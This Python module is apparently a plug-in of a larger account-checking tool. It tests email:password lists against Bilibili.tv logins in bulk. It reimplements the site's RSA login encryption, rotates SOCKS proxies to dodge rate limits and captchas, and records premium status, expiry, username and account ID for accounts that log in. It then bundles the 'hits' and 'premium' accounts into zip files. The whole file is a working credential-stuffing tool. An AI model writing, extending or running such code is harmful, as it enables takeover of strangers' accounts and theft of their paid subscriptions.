"""Bilibili.tv (Bstation / BiliIntl) checker (requests-only).

Route proven live 2026-12-15:
GET passport.bilibili.tv/x/intl/passport-login/web/key -> RSA
PKCS#1 v1.5 encrypt (hash+password, manual pow() — no crypto lib
in the venv) -> POST .../web/login/password. Dummy = code -629
"Incorrect account or password" via owned Render egress (direct
times out). Capture: GET api.bilibili.tv/x/intl_vip/web/panel ->
user.user_vip_tag {vip_type_name, content "Your Premium is valid
until Jul 17, 2027" / "The Premium Has Expired"} +
user_vip_explain.vip_tags; benefits panel button Renew/Join
Premium corroborates. Premium only on explicit valid-until /
vip_type_name with future expiry; expired text = Expired, never
Free; login alone with no vip evidence = plan-unknown.
"""
from __future__ import annotations
import base64, datetime, json, os, re
import streamcheck as sc

SERVICE = "Bilibili"; EMOJI = "📺"; CMD = "bilibili"; TV_CMD = "bilibili"
BULK_CAP = 500; BULK_CONCURRENCY = 6; GATE_START = 4; BULK_DELAY_S = 0
STOP_VERDICTS = sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.bilibili.tv"
PASSPORT = "https://passport.bilibili.tv/x/intl/passport-login/web"
API = "https://api.bilibili.tv"
parse_bilibili_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_bilibili_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=("SESSDATA",))
def extract_bilibili_code(text): return None
_PROXIES = [p for p in os.environ.get(
    "BILIBILI_PROXIES",
    "socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18083,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18085").split(",") if p.strip()]
_bad_until = {}
_rr = [0]
def _session(proxy=None):
    return sc.make_session(BASE, BASE + "/",
                           proxy=proxy if proxy is not None
                           else os.environ.get("RESI_PROXY"))
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email), "checked_at": sc.checked_at()}, "token": None}

# --- manual RSA (PEM SubjectPublicKeyInfo -> n,e; PKCS#1 v1.5) ---
def _der_len(b, i):
    l = b[i]; i += 1
    if l < 128: return l, i
    n = l & 127
    return int.from_bytes(b[i:i + n], "big"), i + n
def _der_tlv(b, i):
    tag = b[i]; i += 1
    l, i = _der_len(b, i)
    return tag, b[i:i + l], i + l
def _parse_pem(pem):
    der = base64.b64decode("".join(
        l for l in str(pem).splitlines() if "---" not in l))
    _, seq, _ = _der_tlv(der, 0)
    _, _alg, i = _der_tlv(seq, 0)
    _, bits, _ = _der_tlv(seq, i)
    _, rsa, _ = _der_tlv(bits[1:], 0)
    _, nb, i = _der_tlv(rsa, 0)
    _, eb, _ = _der_tlv(rsa, i)
    return int.from_bytes(nb, "big"), int.from_bytes(eb, "big")
def _rsa_encrypt(msg, pem):
    n, e = _parse_pem(pem)
    k = (n.bit_length() + 7) // 8
    m = str(msg).encode()
    if len(m) > k - 11:
        raise ValueError("password too long for RSA key")
    ps = bytes(b if b else 1 for b in os.urandom(k - len(m) - 3))
    em = b"\x00\x02" + ps + b"\x00" + m
    return base64.b64encode(
        pow(int.from_bytes(em, "big"), e, n).to_bytes(k, "big")).decode()

_MONTHS = {m: i + 1 for i, m in enumerate(
    ("jan", "feb", "mar", "apr", "may", "jun",
     "jul", "aug", "sep", "oct", "nov", "dec"))}
def _parse_expiry(text):
    m = re.search(r"(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)"
                  r"[a-z]*\.?\s+(\d{1,2}),?\s+(\d{4})", str(text or ""), re.I)
    if m:
        try:
            return datetime.date(int(m.group(3)),
                                 _MONTHS[m.group(1)[:3].lower()],
                                 int(m.group(2))).isoformat()
        except ValueError:
            return None
    m = re.search(r"(\d{4})-(\d{2})-(\d{2})", str(text or ""))
    return m.group(0) if m else None

def build_capture(email, login_data, panel_user, panel_btn=None,
                  benefits=None, live_check=None):
    ld = login_data or {}
    user = panel_user or {}
    tag = user.get("user_vip_tag") if isinstance(
        user.get("user_vip_tag"), dict) else {}
    explain = user.get("user_vip_explain") if isinstance(
        user.get("user_vip_explain"), dict) else {}
    vip_tags = explain.get("vip_tags") if isinstance(
        explain.get("vip_tags"), list) else []
    content = str(tag.get("content") or "")
    vip_type = tag.get("vip_type_name")
    expiry = _parse_expiry(content)
    for t in vip_tags:
        if isinstance(t, dict) and not expiry:
            expiry = _parse_expiry(t.get("content"))
            vip_type = vip_type or t.get("vip_type_name")
    expired_text = "expired" in content.lower()
    days = sc.days_left(expiry) if expiry else None
    if expired_text:
        is_premium, status, plan = False, "Expired", None
    elif expiry and days is not None and days >= 0:
        is_premium, status = True, "Active"
        plan = ("%s Premium" % vip_type) if vip_type else "Premium"
    elif expiry and days is not None and days < 0:
        is_premium, status, plan = False, "Expired", None
    elif str(panel_btn or "").lower().startswith("renew"):
        # Renew button = current premium, expiry not exposed.
        is_premium, status, plan = True, "Active", "Premium"
    elif str(panel_btn or "").lower().startswith("join"):
        is_premium, status, plan = False, "Free", "Free"
    else:
        is_premium, status, plan = None, None, None
    profile = ld.get("user_profile") if isinstance(
        ld.get("user_profile"), dict) else {}
    cap = {
        "membership": plan if plan else (
            "Expired" if status == "Expired" else "Plan unknown"),
        "plan": plan, "is_premium": is_premium,
        "plan_active": True if is_premium else None,
        "plan_unknown": True if is_premium is None else None,
        "subscription_status": status,
        "is_expired": True if status == "Expired" else None,
        "vip_type": vip_type,
        "expiry": expiry, "days_left": days,
        "vip_validity": content or None,
        "vip_tags": ["%s: %s" % (t.get("vip_type_name"), t.get("content"))
                     for t in vip_tags if isinstance(t, dict)
                     and t.get("content")] or None,
        "benefits": benefits or None,
        "panel_button": panel_btn,
        "username": profile.get("name") or None,
        "account_id": ld.get("mid"),
        "is_new": True if ld.get("is_new") else None,
        "email_masked": sc.mask_email(email),
        "extra_fields": {
            k: v for k, v in {
                "vip_explain_title": explain.get("title"),
                "vip_explain_text": " ".join(
                    str(x.get("text") or "") for x in
                    (explain.get("vip_explain_text") or [])
                    if isinstance(x, dict)).strip() or None,
            }.items() if v} or None,
        "login_route": "passport.bilibili.tv RSA password login + intl_vip panel",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items() if v not in (None, "", [], {})}

def _json(resp):
    try:
        data = resp.json()
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}

def _check_once(email, password, s):
    try:
        key_resp = sc.request(
            s, "get", PASSPORT + "/key?lang=en-US",
            headers={"Referer": BASE + "/"}, timeout=12)
        key_data = _json(key_resp).get("data") or {}
        if not key_data.get("key"):
            cls = sc.classify_error(SERVICE, key_resp.status_code,
                                    key_resp.text or "")
            if cls: return _fail(cls[0], cls[1], email)
            return _fail("network_error",
                         "Bilibili login key unavailable.", email)
        resp = sc.request(
            s, "post", PASSPORT + "/login/password?lang=en-US",
            data={"username": email,
                  "password": _rsa_encrypt(
                      str(key_data.get("hash") or "") + password,
                      key_data["key"]),
                  "keep_me": "true", "s_locale": "en_US",
                  "isTrusted": "true"},
            headers={"Referer": BASE + "/", "Origin": BASE},
            timeout=15)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name else "network_error",
                     "Bilibili login network error (%s)." % type(exc).__name__, email)
    data = _json(resp)
    code, msg = data.get("code"), str(data.get("message") or "")
    if resp.status_code == 429 or code in (-509, -412):
        return _fail("rate_limited", "Bilibili rate-limited login.", email)
    if code != 0:
        low = msg.lower()
        if "incorrect" in low or code == -629:
            return _fail("wrong_password",
                         "Bilibili account/password doesn't match.", email)
        if any(w in low for w in ("captcha", "verify", "verification",
                                  "risk", "security")):
            return _fail("bot_blocked",
                         "Bilibili verification required on login.", email)
        if any(w in low for w in ("banned", "suspended", "disabled",
                                  "locked", "frozen")):
            return _fail("problem",
                         "Bilibili account problem: %s" % msg[:80], email)
        cls = sc.classify_error(SERVICE, resp.status_code, resp.text or "")
        if cls: return _fail(cls[0], cls[1], email)
        return _fail("login_rejected",
                     "Bilibili login rejected (%s)." % (msg[:80] or code), email)
    login_data = data.get("data") or {}
    panel_user, panel_btn, benefits = {}, None, None
    try:
        panel = sc.request(
            s, "get", API + "/x/intl_vip/web/panel"
            "?s_locale=en_US&platform=web",
            headers={"Referer": BASE + "/vip/purchase"}, timeout=20)
        panel_user = ((_json(panel).get("data") or {}).get("user")
                      or {})
    except Exception:
        pass
    try:
        ben = sc.request(
            s, "get", API + "/intl/gateway/web/v2/vip/benefits/panel"
            "?s_locale=en_US&from_page=nav&platform=web",
            headers={"Referer": BASE + "/"}, timeout=12)
        bdata = _json(ben).get("data") or {}
        panel_btn = (bdata.get("bottom_button") or {}).get("name")
        benefits = [b.get("name") for b in
                    (bdata.get("benefits_list") or [])
                    if isinstance(b, dict) and b.get("name")] or None
    except Exception:
        pass
    cap = build_capture(email, login_data, panel_user, panel_btn,
                        benefits, "login ok")
    return {"alive": True, "verdict": "alive", "detail": "Bilibili login ok.",
            "email": email, "capture": cap, "token": None}

def check_bilibili_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session)
    import time
    last = None
    _rr[0] += 1
    proxies = _PROXIES[_rr[0] % len(_PROXIES):] + _PROXIES[:_rr[0] % len(_PROXIES)] if _PROXIES else []
    # Max 3 egress tries (was all 5 x long timeouts = cooling);
    # captcha rotates too (some egress IPs get captcha, others
    # real wrong_password — dummy-proven 2026-12-15).
    tried = 0
    for proxy in proxies:
        if _bad_until.get(proxy, 0) > time.time():
            continue
        if tried >= 3:
            break
        tried += 1
        result = _check_once(email, password, _session(proxy))
        if result["verdict"] not in ("rate_limited", "bot_blocked",
                                     "captcha", "network_error",
                                     "network_timeout"):
            return result
        _bad_until[proxy] = time.time() + 120
        last = result
    if last is not None:
        return last
    return _check_once(email, password, _session())

def check_bilibili_cookies(cookies, source_name=""):
    return _fail("unsupported", "Bilibili cookie check not supported; use mail:pass.")
def try_bilibili_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported", "detail": "Bilibili has no TV code login."}

CAPTURE_ROWS = [("Membership","membership"),("Plan","plan"),("Status","subscription_status"),
 ("Premium","is_premium"),("VIP type","vip_type"),("Expiry","expiry"),
 ("Days left","days_left"),("Validity","vip_validity"),("VIP tags","vip_tags"),
 ("Benefits","benefits"),("Panel button","panel_button"),
 ("Username","username"),("Email","email_masked"),("Account ID","account_id"),
 ("New account","is_new"),("Extra fields","extra_fields"),
 ("Login route","login_route"),("Live check","live_check"),("Checked at","checked_at")]
_FREE_NA = {"vip_type","expiry","days_left","vip_validity","vip_tags","benefits"}
_GROUPS = [("Plan","crown","👑",("membership","plan","subscription_status","is_premium","vip_type","expiry","days_left","vip_validity","vip_tags","benefits","panel_button")),
 ("Account","user","👤",("username","email_masked","account_id","is_new","extra_fields")),
 ("Check","key","🔑",("login_route","live_check","checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_bilibili_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS, _FREE_NA, footer)
def format_bilibili_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_bilibili_progress(done, total, hits=0, premium=0, free=0, failed=0, stage="checking", skipped=0, elapsed_s=None, last_hits=None, bad=None, errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium, free, failed, stage, skipped, elapsed_s=elapsed_s, last_hits=last_hits, bad=bad, errors=errors, on_hold=on_hold, expired=expired)
def format_bilibili_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta, stopped)
def render_results_file(results, source_name="", meta=None, stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name)
